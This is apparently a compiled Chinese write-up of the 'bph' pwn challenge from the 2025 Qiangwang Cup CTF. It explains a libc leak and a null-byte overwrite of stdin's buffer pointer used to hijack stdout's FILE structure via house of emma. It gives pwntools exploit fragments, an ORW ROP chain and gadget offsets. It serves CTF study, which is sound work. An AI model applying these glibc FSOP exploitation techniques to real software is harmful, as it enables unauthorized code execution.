---
赛事: 强网杯（第九届）
年份: 2025
阶段: 初赛
题目: bph
方向: Pwn
来源: https://xz.aliyun.com/news/19258, https://cn-sec.com/archives/4597169.html, https://cn-sec.com/archives/4597026.html
抓取时间: 2026-12-13
完整度: 完整
---

# bph / Pwn

## 题面
> pwn me.

## 分析

### 1. 泄露 libc
程序**没有给 libc**，但存在一个可泄露点：调试确认泄漏出的是 **`free` 的地址** → 用 libc-database 反查版本，得到 libc（SAINTSEC 记录 libc 名为 `libc.so1.6`）。

### 2. 漏洞：`getc(stdin)` 之后的输入处理
`add` 功能里用 `getc(stdin)` 读入，存在对 `stdin` 结构体/缓冲区的可控写。核心技巧（xz.aliyun WP 专门为本题写了一篇）：

> **任意地址写 00 + 程序有 IO_FILE 获取输入场景（fgets/fread）时**，可以改写 `stdin->_IO_buf_base` 的末位字节为 `00`，把输入缓冲区扩大/迁移到目标 IO_FILE 上；再利用下次输出时对虚表的调用（`_IO_sputn`，vtable + 0x38），配合 **house of emma** 与 **house of cat** 劫持控制流。

具体到本题：
1. 用一个「写 0 字节」的原语把 `stdin->_IO_buf_base` 的低字节改成 `\x00`，使其指向 `stdout`/`stderr` 附近（这三者在 libc 里相邻）；
2. 下次 `fgets` 读入时，数据直接写进 `stdout` 的 `_IO_FILE` 结构体 → 任意控制 `stdout`；
3. 把 `stdout` 的 vtable 改成 `_IO_wfile_jumps + 0x10`，走 `_IO_wfile_overflow` → `_IO_wdoallocbuf` → `_IO_WDOALLOCATE(fp)` 调用 `fp->_wide_data->_wide_vtable->__doallocate(fp)`，即 **house of emma**；
4. `_wide_vtable` 指向 `setcontext`，用 `setcontext + 61` 恢复寄存器；
5. 栈迁移到预先布置的 ROP 链，执行 ORW 读 flag。

### 3. SAINTSEC 的 exp 关键片段
```python
p.sendafter(b" token: ", b"A" * 0x28)
p.recvuntil(b"A" * 0x28)
libc.address = u64(p.recv(6).ljust(8, b"\x00")) - 0xaddae      # 泄的是 free

target = libc.address + 0x203918 + 1                            # stdin->_IO_buf_base 末位 +1
stdin_offset = libc.address + 0x203900
stdout       = libc.address + 0x2045c0

add(target, "")
payload = p64(stdin_offset) * 3 + p64(stdin_offset + 0x18)      # 把 stdin 的若干指针指向自身
p.sendafter(b"Choice: ", payload)
p.sendafter(b"Choice: ", p64(stdout) + p64(stdout + 0x100))     # buf_base / buf_end 指到 stdout
...
payload  = b"/flag\x00\x00\x00" + p64(0) + p64(0)
payload += p64(setcontext + 61) + p64(stdout)
payload  = payload.ljust(0x68, b"\x00") + p64(stdout)
payload += p64(0)                  # _chain / fd
payload += p64(stdout)             # _IO_read_ptr
payload  = payload.ljust(0xa0, b"\x00")
payload += p64(stdout) + p64(setcontext + 294)   # mov rcx; push rcx
payload += p64(libc.sym["read"])
payload  = payload.ljust(0xd8, b"\x00")
payload += p64(libc.sym["_IO_wfile_jumps"] + 0x10)
```

ORW：
```python
orw  = p64(pop_rdi) + p64(stdout + 0x98) + p64(pop_rsi) + p64(0) + p64(libc.sym["open"])
orw += p64(pop_rdi) + p64(3) + p64(pop_rsi) + p64(stdout + 500)
orw += p64(pop_rdx) + p64(0x50) * 5 + p64(libc.sym["read"])
orw += p64(pop_rdi) + p64(1) + p64(libc.sym["write"])
orw += b"/flag\x00\x00\x00"
```

### 4. Ginkgo 版（另一种 FSOP 路径）
Ginkgo 用 `_IO_2_1_stdout_` 伪造 `_IO_FILE`，把 vtable 换成 `_IO_wfile_jumps + 0x10`，配合 `setcontext + 61`（或 `setcontext + 294` 那条 `mov rcx; push rcx`），最后 ROP 做 `open/read/write` 读 `/flag`。

## 脚本
`exp.py`（SAINTSEC 版完整链）。

## flag
公开题解未给出 flag 明文。

## 备注
- 本题的技术点被先知单独写成一篇文章：《2025 强网杯S9 pwn - bph 复盘详解：一个任意地址写 00 到 RCE 的新技巧》（<https://xz.aliyun.com/news/19258>）。
- gadget（SAINTSEC 记录）：`pop_rdi 0x10f78b`、`pop_rsi 0x110a7d`、`pop_rdx 0xb503c`、`leave_ret 0x299d2`、`swapcontext 0x5815D`、`svcudp_reply 0x17923D`。
